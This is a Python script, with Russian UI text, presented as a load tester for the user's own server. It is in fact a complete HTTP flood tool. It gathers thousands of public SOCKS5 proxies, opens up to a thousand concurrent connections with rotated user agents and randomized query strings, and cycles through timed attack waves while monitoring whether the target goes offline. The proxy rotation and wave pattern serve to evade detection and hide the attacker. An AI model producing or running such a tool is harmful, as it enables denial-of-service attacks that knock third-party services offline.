import asyncio
import socket
import socks
import random
import os
import sys
import time
import urllib.request

# Глобальная статистика
stats = {
    "sent_packets": 0,
    "failed_packets": 0,
    "bytes_sent": 0,
    "active_connections": 0,
    "target_status": "Проверка...",
    "mode": "Ожидание",
    "wave_phase": "STORM",
    "wave_timer": 0,
    "proxies_loaded": 0
}

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2.1 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36"
]

PROXY_SOURCES = [
    "https://proxyscrape.com",
    "https://githubusercontent.com",
    "https://githubusercontent.com"
]

def fetch_public_proxies():
    print("[*] Сборка пула публичных прокси-серверов...")
    unique_proxies = set()
    
    for url in PROXY_SOURCES:
        try:
            req = urllib.request.Request(url, headers={'User-Agent': random.choice(USER_AGENTS)})
            with urllib.request.urlopen(req, timeout=5) as response:
                content = response.read().decode('utf-8', errors='ignore')
                for line in content.splitlines():
                    line = line.strip()
                    if line and ':' in line and not line.startswith('#'):
                        unique_proxies.add(line)
        except Exception:
            continue
            
    proxies = []
    for item in unique_proxies:
        try:
            ip, port = item.split(':')
            proxies.append((ip, int(port)))
        except:
            pass
            
    return proxies[:5000]

async def wave_controller():
    phases = [
        {"name": "STORM", "duration": 25},
        {"name": "CALM", "duration": 8},
        {"name": "PULSE", "duration": 15}
    ]
    while True:
        for phase in phases:
            stats["wave_phase"] = phase["name"]
            stats["wave_timer"] = phase["duration"]
            while stats["wave_timer"] > 0:
                await asyncio.sleep(1)
                stats["wave_timer"] -= 1

async def check_target_alive(host, port):
    while True:
        try:
            _, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=3.0
            )
            writer.close()
            await writer.wait_closed()
            stats["target_status"] = "● ONLINE"
        except Exception:
            stats["target_status"] = "● OFFLINE / FILTERED"
        await asyncio.sleep(5)

async def send_multiplexed_http(target_host, target_port, proxy, semaphore):
    if stats["wave_phase"] == "CALM":
        return

    async with semaphore:
        stats["active_connections"] += 1
        loop = asyncio.get_event_loop()
        
        try:
            if proxy:
                s = socks.socksocket()
                s.set_proxy(socks.SOCKS5, proxy[0], proxy[1])
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            
            s.setblocking(False)
            await asyncio.wait_for(loop.sock_connect(s, (target_host, target_port)), timeout=2.0)
            
            requests_count = random.randint(3, 10) if stats["wave_phase"] == "PULSE" else random.randint(10, 25)
            
            for _ in range(requests_count):
                if stats["wave_phase"] == "CALM":
                    break
                
                ua = random.choice(USER_AGENTS)
                path = f"/?ref={random.randint(10000, 99999)}"
                http_request = (
                    f"GET {path} HTTP/1.1\r\n"
                    f"Host: {target_host}\r\n"
                    f"User-Agent: {ua}\r\n"
                    f"Connection: keep-alive\r\n\r\n"
                ).encode('utf-8')
                
                await loop.sock_sendall(s, http_request)
                
                stats["sent_packets"] += 1
                stats["bytes_sent"] += len(http_request)
                
                if stats["wave_phase"] == "PULSE":
                    await asyncio.sleep(random.uniform(0.1, 0.3))
                else:
                    await asyncio.sleep(random.uniform(0.01, 0.03))
                    
        except Exception:
            stats["failed_packets"] += 1
        finally:
            try:
                s.close()
            except:
                pass
            stats["active_connections"] -= 1

async def traffic_generator(target_host, target_port, proxy_list, max_conns):
    semaphore = asyncio.Semaphore(max_conns)
    while True:
        if stats["wave_phase"] == "CALM":
            await asyncio.sleep(0.1)
            continue
            
        proxy = random.choice(proxy_list) if proxy_list else None
        asyncio.create_task(send_multiplexed_http(target_host, target_port, proxy, semaphore))
        await asyncio.sleep(0.002)

async def display_dashboard(target_host, target_port, max_conns):
    start_time = time.time()
    while True:
        # Полная и безопасная очистка экрана для Android
        sys.stdout.write("\033[H\033[J")
        
        elapsed = time.time() - start_time
        mb_sent = stats["bytes_sent"] / (1024 * 1024)
        speed = (stats["bytes_sent"] / 1024) / elapsed if elapsed > 0 else 0
        
        print("=" * 50)
        print(f" АСИНХРОННЫЙ МОНИТОР НАГРУЗКИ: {target_host}:{target_port}")
        print("=" * 50)
        print(f" Статус сервера:     {stats['target_status']}")
        print(f" Режим работы:       {stats['mode']}")
        print(f" Прокси в пуле:      {stats['proxies_loaded']}")
        print(f" Текущая фаза волны: {stats['wave_phase']} [{stats['wave_timer']}s]")
        print("-" * 50)
        print(f" Активных сессий:    {stats['active_connections']} / {max_conns}")
        print(f" Отправлено HTTP:    {stats['sent_packets']}")
        print(f" Тайм-ауты / Сбои:   {stats['failed_packets']}")
        print(f" Трафик объема:      {mb_sent:.2f} MB")
        print(f" Текущая скорость:   {speed:.2f} KB/s")
        print("=" * 50)
        print(" [ Нажмите Ctrl+C для выхода ]")
        
        sys.stdout.flush()
        await asyncio.sleep(0.5)

async def main():
    os.system('clear')
    print("=== НАСТРОЙКА КОРРЕКТНОГО ЗАПУСКА ===")
    target_host = input("IP или Домен вашего сервера: ").strip()
    try:
        target_port = int(input("Порт сервера (например, 80): ").strip())
    except:
        target_port = 80
        
    use_auto = input("Скачать прокси из открытых баз? (y/n): ").strip().lower()
    
    if use_auto in ['y', '', 'yes']:
        proxy_list = fetch_public_proxies()
        stats["proxies_loaded"] = len(proxy_list)
        stats["mode"] = "ОТКРЫТЫЙ ПУЛ SOCKS5"
    else:
        stats["mode"] = "ПРЯМАЯ СЕТЬ / SYSTEM VPN"
        proxy_list = []
        
    try:
        max_conns = int(input("Максимум сессий (рекомендуется 500-1000): ").strip())
    except:
        max_conns = 1000

    print("\n[+] Развертывание асинхронной среды...")
    await asyncio.sleep(1)

    asyncio.create_task(check_target_alive(target_host, target_port))
    asyncio.create_task(wave_controller())
    asyncio.create_task(display_dashboard(target_host, target_port, max_conns))
    
    await traffic_generator(target_host, target_port, proxy_list, max_conns)

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        os.system('clear')
        print("\n[-] Нагрузочное тестирование остановлено.\n")
